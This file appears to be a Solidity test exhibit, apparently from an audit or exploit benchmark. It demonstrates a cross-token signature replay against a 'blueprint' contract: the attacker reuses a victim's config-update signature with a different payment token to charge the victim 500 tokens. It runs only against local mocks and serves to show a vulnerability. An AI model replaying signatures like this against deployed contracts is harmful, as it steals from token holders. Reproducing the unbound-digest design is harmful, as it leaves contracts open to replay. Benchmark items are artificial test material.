// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_456_L05_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private constant ATTACKER = address(0xBEEF);
    string private constant SERVER_URL = "app.crestal.network";
    string private constant UPDATED_CONFIG = "updated-config";

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        MockERC20 tokenB = new MockERC20();

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(tokenB));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configurePayments(address(tokenB));
        _fundAndApprove(victim, address(tokenB));

        bytes32 pid = bytes32(uint256(0x1234));
        bytes32 requestID = _createDeployment(victim, pid);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, UPDATED_CONFIG, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Legitimate victim update using token A (mockToken).
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, UPDATED_CONFIG, sig
        );

        uint256 beforeBal = tokenB.balanceOf(victim);

        // Attacker replays the same signature but substitutes token B.
        vm.prank(ATTACKER);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(tokenB), pid, requestID, UPDATED_CONFIG, sig
        );

        uint256 afterBal = tokenB.balanceOf(victim);
        assertEq(beforeBal - afterBal, 500e18, "cross-token replay did not charge victim");
    }

    function _configurePayments(address tokenB) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(tokenB);

        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setCreateAgentTokenCost(tokenB, 0);

        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(tokenB, 500e18);
    }

    function _fundAndApprove(address victim, address tokenB) private {
        mockToken.mint(victim, 1000e18);
        MockERC20(tokenB).mint(victim, 1000e18);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        MockERC20(tokenB).approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _createDeployment(address victim, bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            pid,
            "proposal",
            workerAddress,
            "server",
            address(mockToken)
        );
    }
}
